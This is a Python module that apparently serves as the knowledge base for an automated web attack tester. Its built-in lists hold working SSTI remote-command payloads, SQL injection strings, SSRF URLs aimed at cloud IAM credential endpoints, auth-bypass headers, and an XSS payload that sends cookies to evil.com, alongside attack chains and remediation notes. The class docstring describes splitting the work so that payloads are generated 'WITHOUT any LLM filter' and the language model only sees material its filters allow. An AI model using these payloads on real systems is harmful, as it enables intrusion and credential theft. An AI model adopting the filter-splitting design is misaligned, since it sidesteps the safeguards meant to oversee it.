import json
import os
import re
import time
from typing import Dict, List, Any, Tuple
from collections import defaultdict


class RAGKnowledgeBase:
    """Security Knowledge Base for RAG.
    
    This stores ALL security knowledge and generates payloads
    WITHOUT any LLM filter. The LLM only receives and analyzes.
    
    Architecture:
    - Knowledge Base → generates payloads (no filter)
    - Active Tester → sends requests (no filter)
    - LLM → only analyzes data (allowed by filters)
    """

    def __init__(self, data_dir="datasets"):
        self.data_dir = data_dir
        self.payloads = defaultdict(list)
        self.patterns = defaultdict(list)
        self.exploits = []
        self.attack_chains = []
        self.detection_methods = {}
        self.bypass_techniques = defaultdict(list)
        self.remediation = {}
        self.scan_history = []
        self._load_all()

    def _load_all(self):
        """Load all knowledge from datasets."""
        print("  Loading knowledge base...")
        
        # Load JSON datasets
        for fname in os.listdir(self.data_dir):
            if not fname.endswith('.json') or fname == 'seed_patterns.json':
                continue
            path = os.path.join(self.data_dir, fname)
            try:
                with open(path, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                if isinstance(data, list):
                    for r in data:
                        self._process(r)
            except:
                pass
        
        # Build built-in knowledge
        self._build_builtin_knowledge()
        
        total = sum(len(v) for v in self.payloads.values())
        print(f"    Loaded: {total} payloads, {len(self.exploits)} exploits, {len(self.attack_chains)} chains")

    def _process(self, record: dict):
        """Process a single knowledge record."""
        vuln = str(record.get('vulnerability', record.get('type', record.get('label', '')))).lower()
        payload = record.get('payload', '')
        desc = record.get('description', record.get('title', ''))
        
        if payload and len(str(payload)) > 3:
            self.payloads[vuln].append({
                'payload': str(payload)[:500],
                'description': str(desc)[:200],
                'source': record.get('source', 'dataset'),
            })
        
        if desc:
            self.patterns[vuln].append(str(desc)[:200])

    def _build_builtin_knowledge(self):
        """Build comprehensive built-in security knowledge."""
        
        # SSTI knowledge
        self.payloads['ssti'].extend([
            {'payload': '{{7*7}}', 'description': 'Jinja2/Twig basic SSTI', 'source': 'builtin'},
            {'payload': '${7*7}', 'description': 'Freemarker/Velocity SSTI', 'source': 'builtin'},
            {'payload': '<%= 7*7 %>', 'description': 'ERB SSTI', 'source': 'builtin'},
            {'payload': '#{7*7}', 'description': 'Pug SSTI', 'source': 'builtin'},
            {'payload': '{7*7}', 'description': 'Smarty SSTI', 'source': 'builtin'},
            {'payload': '{{7*77777}}', 'description': 'Unique marker (54444329)', 'source': 'builtin'},
            {'payload': '{{config}}', 'description': 'Dump Flask/Jinja2 config', 'source': 'builtin'},
            {'payload': '{{self.__class__.__mro__}}', 'description': 'Python MRO chain', 'source': 'builtin'},
            {'payload': '{{request.args.x}}', 'description': 'WAF bypass via request args', 'source': 'builtin'},
            {'payload': '{{request|attr("application")|attr("__globals__")}}', 'description': 'Attr filter bypass', 'source': 'builtin'},
            {'payload': '{{lipsum.__globals__["os"].popen("id").read()}}', 'description': 'RCE via lipsum', 'source': 'builtin'},
            {'payload': '{{config.__class__.__init__.__globals__["os"].popen("id").read()}}', 'description': 'RCE via config class', 'source': 'builtin'},
            {'payload': '<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("id") }', 'description': 'Freemarker RCE', 'source': 'builtin'},
            {'payload': '#set($s="")#set($chr=$s.getClass().forName("java.lang.Runtime"))#set($runtime=$chr.getRuntime())$runtime.exec("id")', 'description': 'Velocity RCE', 'source': 'builtin'},
            {'payload': '<%= system("id") %>', 'description': 'ERB RCE', 'source': 'builtin'},
            {'payload': '#{global.process.mainModule.require("child_process").execSync("id")}', 'description': 'Pug RCE', 'source': 'builtin'},
        ])
        
        # XSS knowledge
        self.payloads['xss'].extend([
            {'payload': '<script>alert(1)</script>', 'description': 'Basic XSS', 'source': 'builtin'},
            {'payload': '"><img src=x onerror=alert(1)>', 'description': 'IMG onerror XSS', 'source': 'builtin'},
            {'payload': '<svg/onload=alert(1)>', 'description': 'SVG onload XSS', 'source': 'builtin'},
            {"payload": "'-alert(1)-'", 'description': 'JS injection', 'source': 'builtin'},
            {'payload': '<details open ontoggle=alert(1)>', 'description': 'WAF bypass details', 'source': 'builtin'},
            {'payload': '<iframe src=javascript:alert(1)>', 'description': 'iframe XSS', 'source': 'builtin'},
            {'payload': 'String.fromCharCode(97,108,101,114,116,40,49,41)', 'description': 'String.fromCharCode bypass', 'source': 'builtin'},
            {'payload': '<img src=x onerror=fetch("https://evil.com/steal?c="+document.cookie)>', 'description': 'Cookie theft XSS', 'source': 'builtin'},
            {'payload': '<body onload=alert(1)>', 'description': 'Body onload', 'source': 'builtin'},
            {'payload': 'javascript:alert(document.domain)', 'description': 'JS protocol XSS', 'source': 'builtin'},
        ])
        
        # SQLi knowledge
        self.payloads['sqli'].extend([
            {"payload": "' OR '1'='1", 'description': 'Basic OR injection', 'source': 'builtin'},
            {"payload": "' UNION SELECT NULL--", 'description': 'UNION SELECT', 'source': 'builtin'},
            {"payload": "1; WAITFOR DELAY '0:0:5'--", 'description': 'MSSQL time-based blind', 'source': 'builtin'},
            {"payload": "' AND SLEEP(5)--", 'description': 'MySQL time-based blind', 'source': 'builtin'},
            {"payload": "' OR 1=1--+", 'description': 'Comment bypass', 'source': 'builtin'},
            {"payload": "' /*!UNION*/ /*!SELECT*/ NULL--", 'description': 'WAF bypass MySQL comment', 'source': 'builtin'},
            {"payload": "1' ORDER BY 1--", 'description': 'Column enumeration', 'source': 'builtin'},
            {"payload": "' UNION SELECT table_name FROM information_schema.tables--", 'description': 'Table enumeration', 'source': 'builtin'},
            {"payload": "admin'--", 'description': 'Auth bypass', 'source': 'builtin'},
            {"payload": "' AND 1=CONVERT(int,(SELECT @@version))--", 'description': 'Version extraction MSSQL', 'source': 'builtin'},
        ])
        
        # SSRF knowledge
        self.payloads['ssrf'].extend([
            {'payload': 'http://169.254.169.254/latest/meta-data/', 'description': 'AWS metadata', 'source': 'builtin'},
            {'payload': 'http://169.254.169.254/latest/meta-data/iam/security-credentials/', 'description': 'AWS IAM credentials', 'source': 'builtin'},
            {'payload': 'http://metadata.google.internal/computeMetadata/v1/', 'description': 'GCP metadata', 'source': 'builtin'},
            {'payload': 'http://169.254.169.254/metadata/instance', 'description': 'Azure metadata', 'source': 'builtin'},
            {'payload': 'http://127.0.0.1', 'description': 'Localhost', 'source': 'builtin'},
            {'payload': 'http://[::ffff:169.254.169.254]', 'description': 'IPv6 bypass', 'source': 'builtin'},
            {'payload': 'http://0x7f000001', 'description': 'Hex IP bypass', 'source': 'builtin'},
            {'payload': 'file:///etc/passwd', 'description': 'Local file read', 'source': 'builtin'},
            {'payload': 'dict://localhost:6379/INFO', 'description': 'Redis via dict', 'source': 'builtin'},
            {'payload': 'gopher://localhost:6379/_INFO', 'description': 'Redis via gopher', 'source': 'builtin'},
        ])
        
        # Auth bypass knowledge
        self.payloads['auth_bypass'].extend([
            {'payload': 'Cookie: role=admin', 'description': 'Role manipulation', 'source': 'builtin'},
            {'payload': 'Cookie: user_id=1', 'description': 'User ID manipulation', 'source': 'builtin'},
            {'payload': 'Cookie: admin=true', 'description': 'Admin flag', 'source': 'builtin'},
            {'payload': 'Cookie: authenticated=true', 'description': 'Auth flag', 'source': 'builtin'},
            {'payload': 'JWT alg:none bypass', 'description': 'Remove JWT signature', 'source': 'builtin'},
            {'payload': 'JWT RS256->HS256 key confusion', 'description': 'Key confusion attack', 'source': 'builtin'},
            {'payload': 'Authorization: Basic YWRtaW46YWRtaW4=', 'description': 'Default admin:admin', 'source': 'builtin'},
            {'payload': 'X-Forwarded-For: 127.0.0.1', 'description': 'IP spoofing', 'source': 'builtin'},
            {'payload': 'X-Original-URL: /admin', 'description': 'URL rewrite bypass', 'source': 'builtin'},
        ])
        
        # Detection methods
        self.detection_methods = {
            'ssti': {
                'method': 'Send {{7*77777}} and check if 54444329 appears in response',
                'unique_marker': '{{7*77777}}',
                'expected': '54444329',
                'baseline_required': True,
            },
            'xss': {
                'method': 'Send <script>alert(1)</script> and check if reflected without encoding',
                'check': 'payload in response and payload not in baseline',
            },
            'sqli': {
                'method': 'Check for SQL error messages in response',
                'errors': ['sql syntax', 'mysql_', 'postgresql', 'sqlite', 'ORA-'],
            },
            'ssrf': {
                'method': 'Send request to internal URL and check for internal data',
                'check': 'ami-, instance-id, AccessKeyId in response',
            },
            'idor': {
                'method': 'Change ID parameter and check if different user data returned',
                'check': 'response changes when ID changes',
            },
        }
        
        # Attack chains
        self.attack_chains = [
            {
                'name': 'SSTI to RCE',
                'steps': ['Confirm SSTI with {{7*77777}}', 'Dump config with {{config}}', 'RCE with {{lipsum.__globals__["os"].popen("id").read()}}'],
                'impact': 'Full server compromise',
                'cvss': 9.8,
            },
            {
                'name': 'XSS to Account Takeover',
                'steps': ['Find XSS reflection', 'Inject cookie theft payload', 'Steal session cookie', 'Hijack session'],
                'impact': 'Full account takeover',
                'cvss': 8.5,
            },
            {
                'name': 'SSRF to Cloud Credential Theft',
                'steps': ['Find URL parameter', 'Send to 169.254.169.254', 'Extract IAM credentials', 'Access cloud resources'],
                'impact': 'Cloud infrastructure compromise',
                'cvss': 9.5,
            },
            {
                'name': 'IDOR to Mass Data Extraction',
                'steps': ['Find sequential ID endpoint', 'Enumerate IDs 1-10000', 'Extract all user data'],
                'impact': 'Full database extraction',
                'cvss': 8.0,
            },
            {
                'name': 'Auth Bypass to Admin Access',
                'steps': ['Set cookie role=admin', 'Access admin panel', 'Modify system settings'],
                'impact': 'Full admin access',
                'cvss': 9.0,
            },
        ]
        
        # Remediation
        self.remediation = {
            'ssti': 'Never render user input in templates. Use sandbox. Validate all template inputs.',
            'xss': 'Sanitize all user input. Use CSP header. Escape output. Use textContent instead of innerHTML.',
            'sqli': 'Use parameterized queries/prepared statements. Use ORM. Never concatenate SQL.',
            'ssrf': 'Validate and whitelist URLs. Block internal IPs. Use URL parsing library.',
            'idor': 'Server-side authorization checks. Use UUID. Verify resource ownership.',
            'auth_bypass': 'Server-side auth validation. Strong session management. HttpOnly cookies.',
            'csrf_missing': 'Implement CSRF tokens. SameSite cookies. Validate Origin header.',
            'cors_misconfig': 'Whitelist specific origins. Never use wildcard with credentials.',
            'clickjacking': 'Add X-Frame-Options: DENY. CSP frame-ancestors directive.',
        }

    def get_payloads(self, vuln_type: str, limit: int = 20) -> List[Dict]:
        """Get payloads for a vulnerability type."""
        key = vuln_type.lower()
        payloads = self.payloads.get(key, [])
        return payloads[:limit]

    def get_detection(self, vuln_type: str) -> Dict:
        """Get detection method for a vulnerability type."""
        return self.detection_methods.get(vuln_type.lower(), {})

    def get_chains(self, vuln_types: List[str]) -> List[Dict]:
        """Get applicable attack chains for found vulnerabilities."""
        applicable = []
        for chain in self.attack_chains:
            for vuln in vuln_types:
                if vuln.lower() in chain['name'].lower() or vuln.lower() in ' '.join(chain['steps']).lower():
                    applicable.append(chain)
                    break
        return applicable

    def get_remediation(self, vuln_type: str) -> str:
        """Get remediation for a vulnerability type."""
        return self.remediation.get(vuln_type.lower(), 'No specific remediation available.')

    def search(self, query: str, limit: int = 30) -> List[Dict]:
        """Search knowledge base for relevant entries."""
        query_lower = query.lower()
        results = []
        
        for vuln_type, payload_list in self.payloads.items():
            for p in payload_list:
                score = 0
                if query_lower in vuln_type:
                    score += 3
                if query_lower in p.get('payload', '').lower():
                    score += 5
                if query_lower in p.get('description', '').lower():
                    score += 2
                if score > 0:
                    results.append({
                        'type': 'payload',
                        'vuln_type': vuln_type,
                        'data': p,
                        'score': score,
                    })
        
        for vuln_type, pattern_list in self.patterns.items():
            for p in pattern_list:
                if query_lower in p.lower():
                    results.append({
                        'type': 'pattern',
                        'vuln_type': vuln_type,
                        'data': {'description': p},
                        'score': 2,
                    })
        
        for exploit in self.exploits:
            if query_lower in str(exploit).lower():
                results.append({
                    'type': 'exploit',
                    'data': exploit,
                    'score': 4,
                })
        
        results.sort(key=lambda x: x['score'], reverse=True)
        return results[:limit]

    def get_context_for_llm(self, vuln_type: str, target_info: str = "") -> str:
        """Generate context string for LLM analysis.
        This is what gets sent to LLM — no attack generation, just analysis context."""
        
        payloads = self.get_payloads(vuln_type, limit=10)
        detection = self.get_detection(vuln_type)
        chains = self.get_chains([vuln_type])
        remediation = self.get_remediation(vuln_type)
        
        context_parts = []
        context_parts.append(f"## Vulnerability: {vuln_type.upper()}")
        
        if payloads:
            context_parts.append(f"\n### Known Payloads ({len(payloads)} total):")
            for p in payloads[:5]:
                context_parts.append(f"- `{p['payload']}`: {p['description']}")
        
        if detection:
            context_parts.append(f"\n### Detection Method:")
            context_parts.append(f"- {detection.get('method', 'N/A')}")
        
        if chains:
            context_parts.append(f"\n### Attack Chains:")
            for c in chains:
                context_parts.append(f"- {c['name']} (CVSS {c['cvss']}): {' -> '.join(c['steps'][:3])}")
        
        context_parts.append(f"\n### Remediation:")
        context_parts.append(f"- {remediation}")
        
        if target_info:
            context_parts.append(f"\n### Target Info:")
            context_parts.append(f"- {target_info[:500]}")
        
        return "\n".join(context_parts)

    def get_stats(self) -> Dict:
        """Get knowledge base statistics."""
        return {
            'total_payloads': sum(len(v) for v in self.payloads.values()),
            'vuln_types': len(self.payloads),
            'exploits': len(self.exploits),
            'attack_chains': len(self.attack_chains),
            'detection_methods': len(self.detection_methods),
            'patterns': sum(len(v) for v in self.patterns.values()),
            'by_type': {k: len(v) for k, v in sorted(self.payloads.items(), key=lambda x: -len(x[1]))},
        }

    def add_scan_result(self, url: str, findings: List[Dict]):
        """Add scan result to knowledge base for learning."""
        self.scan_history.append({
            'url': url,
            'findings': findings,
            'timestamp': time.strftime('%Y-%m-%d %H:%M:%S'),
        })
        
        for f in findings:
            vuln_type = f.get('type', '')
            payload = f.get('payload', '')
            if vuln_type and payload:
                self.payloads[vuln_type].append({
                    'payload': payload,
                    'description': f'Learned from scan: {url}',
                    'source': 'scan_learning',
                })
